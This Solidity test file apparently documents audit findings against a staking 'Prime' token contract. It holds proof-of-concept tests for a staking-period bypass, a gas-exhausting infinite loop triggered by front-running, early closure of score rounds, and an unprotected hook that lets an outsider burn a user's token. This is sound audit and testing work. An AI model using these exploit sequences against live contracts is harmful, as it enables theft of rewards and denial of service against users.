// SPDX-License-Identifier: BSD-3-Clause
pragma solidity 0.8.13;

import "./ReviewCBase.sol";

contract ReviewCTest is ReviewCBase {
    uint256 constant DAY = 1 days;

    /// C-01: stakedAt survives an irrevocable issue + burn, so the user later claims a revocable
    /// token with a brand-new stake, skipping the 90-day STAKING_PERIOD.
    function test_C01_staleStakedAtAfterIrrevocableBypassesStakingPeriod() public {
        uint256 t0 = block.timestamp;
        vault.deposit(alice, 1000e18); // stakedAt[alice] = t0
        assertEq(prime.stakedAt(alice), t0);

        vm.warp(t0 + 1 * DAY);
        _issue(true, alice); // routine admin action: irrevocable token; stakedAt NOT cleared
        assertEq(prime.stakedAt(alice), t0);

        vm.warp(t0 + 2 * DAY);
        vault.requestWithdrawal(alice, 1000e18); // alice now has 0 effective XVS staked
        assertEq(prime.stakedAt(alice), t0, "stakedAt not reset while holding irrevocable");

        vm.warp(t0 + 3 * DAY);
        vm.prank(admin);
        prime.burn(alice); // routine admin revocation
        assertEq(prime.stakedAt(alice), t0, "stakedAt not reset on burn");

        // much later alice stakes fresh XVS and claims at once; a fresh staker (bob) must wait 90 days
        vm.warp(t0 + 91 * DAY);
        vault.deposit(alice, 1000e18);
        vault.deposit(bob, 1000e18);

        vm.prank(bob);
        vm.expectRevert(bytes4(keccak256("WaitMoreTime()")));
        prime.claim();

        vm.prank(alice);
        prime.claim(); // succeeds: new stake is 0 seconds old
        (bool exists, bool irrevocable) = prime.tokens(alice);
        assertTrue(exists);
        assertFalse(irrevocable);
    }

    /// C-01b: same root cause, claim with zero XVS staked at all.
    function test_C01b_claimWithZeroStake() public {
        uint256 t0 = block.timestamp;
        vault.deposit(alice, 1000e18);
        _issue(true, alice);
        vault.requestWithdrawal(alice, 1000e18);
        vm.prank(admin);
        prime.burn(alice);
        vm.warp(t0 + 90 * DAY);
        (uint256 amt, , uint256 pend) = vault.getUserInfo(address(xvs), 0, alice);
        assertEq(amt - pend, 0);
        vm.prank(alice);
        prime.claim();
        (bool exists, ) = prime.tokens(alice);
        assertTrue(exists);
    }

    function _twoHoldersAndRound() internal {
        vault.deposit(alice, 1000e18);
        vault.deposit(bob, 1000e18);
        vUSDT.setSupply(alice, 1_000_000e18);
        vUSDT.setSupply(bob, 1_000_000e18);
        _issue(false, alice);
        _issue(false, bob);
        vm.prank(admin);
        prime.updateMultipliers(address(vUSDT), 2e18, 2e18); // starts round, pending = 2
        assertEq(prime.pendingScoreUpdates(), 2);
    }

    /// C-02: updateScores `continue`s without i++ for an already-updated user -> infinite loop.
    /// Anyone front-running a keeper batch with one of its users makes the whole batch run out of gas.
    function test_C02_updateScoresInfiniteLoopOnAlreadyUpdatedUser() public {
        _twoHoldersAndRound();
        uint256 round = prime.nextScoreUpdateRoundId();

        address[] memory one = new address[](1);
        one[0] = alice;
        vm.prank(attacker);
        prime.updateScores(one); // front-run: alice updated

        address[] memory batch = new address[](2);
        batch[0] = alice;
        batch[1] = bob;
        (bool ok, ) = address(prime).call{ gas: 10_000_000 }(abi.encodeCall(Prime.updateScores, (batch)));
        assertFalse(ok, "keeper batch must die (out of gas)");
        assertFalse(prime.isScoreUpdated(round, bob));
        assertEq(prime.pendingScoreUpdates(), 1);

        // the same work without the already-updated user costs little gas
        address[] memory onlyBob = new address[](1);
        onlyBob[0] = bob;
        uint256 g = gasleft();
        prime.updateScores(onlyBob);
        assertLt(g - gasleft(), 1_000_000);
    }

    /// C-03: a holder minted after the round started is not counted in pendingScoreUpdates, but
    /// updateScores still decrements it for them; the round closes with an original holder stale.
    function test_C03_midRoundMintClosesRoundEarly() public {
        // carol starts staking well before the round
        vault.deposit(carol, 1000e18);
        vm.warp(block.timestamp + 90 days);

        _twoHoldersAndRound();
        uint256 bobScoreBefore = _score(bob);

        // carol (attacker) claims mid-round and spends one pending slot on herself
        vm.startPrank(carol);
        prime.claim();
        address[] memory c = new address[](1);
        c[0] = carol;
        prime.updateScores(c);
        vm.stopPrank();
        assertEq(prime.pendingScoreUpdates(), 1);

        address[] memory a = new address[](1);
        a[0] = alice;
        prime.updateScores(a);
        assertEq(prime.pendingScoreUpdates(), 0, "round reports complete");

        // bob, an original holder, can no longer be updated through the round
        address[] memory b = new address[](1);
        b[0] = bob;
        vm.expectRevert(bytes4(keccak256("NoScoreUpdatesRequired()")));
        prime.updateScores(b);

        assertFalse(prime.isScoreUpdated(prime.nextScoreUpdateRoundId(), bob));
        // bob's stored score still uses the old multiplier; alice's identical position scores higher
        assertEq(_score(bob), bobScoreBefore);
        assertGt(_score(alice), _score(bob));
    }

    /// C-03b: same root cause via burn: a holder minted mid-round and burned decrements pending.
    function test_C03b_midRoundMintThenBurnClosesRoundEarly() public {
        _twoHoldersAndRound();
        vault.deposit(carol, 1000e18);
        _issue(false, carol); // minted after round start: not counted
        vm.prank(admin);
        prime.burn(carol); // decrements pending anyway
        assertEq(prime.pendingScoreUpdates(), 1);
        address[] memory a = new address[](1);
        a[0] = alice;
        prime.updateScores(a);
        address[] memory b = new address[](1);
        b[0] = bob;
        vm.expectRevert(bytes4(keccak256("NoScoreUpdatesRequired()")));
        prime.updateScores(b);
    }

    /// C-03c: a keeper batch of all current holders underflows pendingScoreUpdates and reverts.
    function test_C03c_fullHolderBatchRevertsAfterMidRoundMint() public {
        vault.deposit(carol, 1000e18);
        vm.warp(block.timestamp + 90 days);
        _twoHoldersAndRound();
        vm.prank(carol);
        prime.claim();
        address[] memory all = new address[](3);
        all[0] = alice;
        all[1] = bob;
        all[2] = carol;
        vm.expectRevert(stdError.arithmeticError);
        prime.updateScores(all);
    }

    /// C-04: xvsUpdated is a hook meant for XVSVault but has no caller check (its sibling
    /// updateAssetsState checks msg.sender). Any outsider drives a user's Prime state transitions.
    function test_C04_xvsUpdatedCallableByAnyone() public {
        // sibling hook rejects outsiders
        vm.prank(attacker);
        vm.expectRevert(bytes4(keccak256("InvalidCaller()")));
        prime.updateAssetsState(address(comptroller), address(usdt));

        // alice holds a revocable token; her vault position changes without the hook being run
        vault.deposit(alice, 1000e18);
        _issue(false, alice);
        vm.store(address(vault), keccak256(abi.encode(alice, uint256(3))), bytes32(uint256(1)));
        (bool exists, ) = prime.tokens(alice);
        assertTrue(exists);

        // outsider calls the hook directly and burns alice's token at a moment of his choosing
        vm.prank(attacker);
        prime.xvsUpdated(alice);
        (exists, ) = prime.tokens(alice);
        assertFalse(exists);
    }
}
